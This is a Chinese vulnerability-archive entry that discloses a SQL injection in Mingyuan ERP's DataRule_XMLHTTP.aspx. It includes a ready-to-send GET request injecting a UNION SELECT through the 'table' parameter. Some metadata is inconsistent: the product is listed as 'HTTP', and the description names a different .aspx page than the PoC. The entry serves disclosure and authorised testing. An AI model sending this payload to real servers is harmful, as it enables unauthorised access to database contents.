---
title: 明源ERP DataRule_XMLHTTP 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 明源云
product: HTTP
published: '2025-07-18'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9685.html
biupoc_url: https://poc.biu.life/ti/Fx5MC1urWOcAjrDmezAemzdr8nbgJYWCxaKbr2aoXX2xrx-Dl9v00KaVNJiSsahcRwIpW7rMBypz9LtR3BPu_xxti752lrh54mhf
references:
- https://www.ddpoc.com/DVB-2025-9685.html
- https://www.cnblogs.com/0day-li/p/19007085
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://github.com/plbplbp/loudong001/blob/main/%E6%98%8E%E6%BA%90%E4%BA%91/%E6%98%8E%E6%BA%90%E4%BA%91ERP%E6%8E%A5%E5%8F%A3VisitorWeb_XMLHTTP.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/4313822.html
---

# 明源ERP DataRule_XMLHTTP 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Fx5MC1urWOcAjrDmezAemzdr8nbgJYWCxaKbr2aoXX2xrx-Dl9v00KaVNJiSsahcRwIpW7rMBypz9LtR3BPu_xxti752lrh54mhf) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：HTTP
- **收录日期**：2025-07-18
- **PoC 状态**：Public

## 描述

明源ERP VisitorWeb_XMLHTTP.aspx 存在SQL注入漏洞，攻击者进而利用此漏洞获取数据库敏感信息。

## PoC

```http
GET /BUAdjust/DataRule/DataRule_XMLHTTP.aspx/?ywtype=getFieldXML&table=-1%27%20union%20select%20@@version-- HTTP/1.1
```

独立文件：[`pocs/2025/2025_明源erp-datarule-xmlhttp-存在sql注入漏洞.http`](../../pocs/2025/2025_明源erp-datarule-xmlhttp-存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-9685.html
- https://www.cnblogs.com/0day-li/p/19007085
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://github.com/plbplbp/loudong001/blob/main/%E6%98%8E%E6%BA%90%E4%BA%91/%E6%98%8E%E6%BA%90%E4%BA%91ERP%E6%8E%A5%E5%8F%A3VisitorWeb_XMLHTTP.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/4313822.html
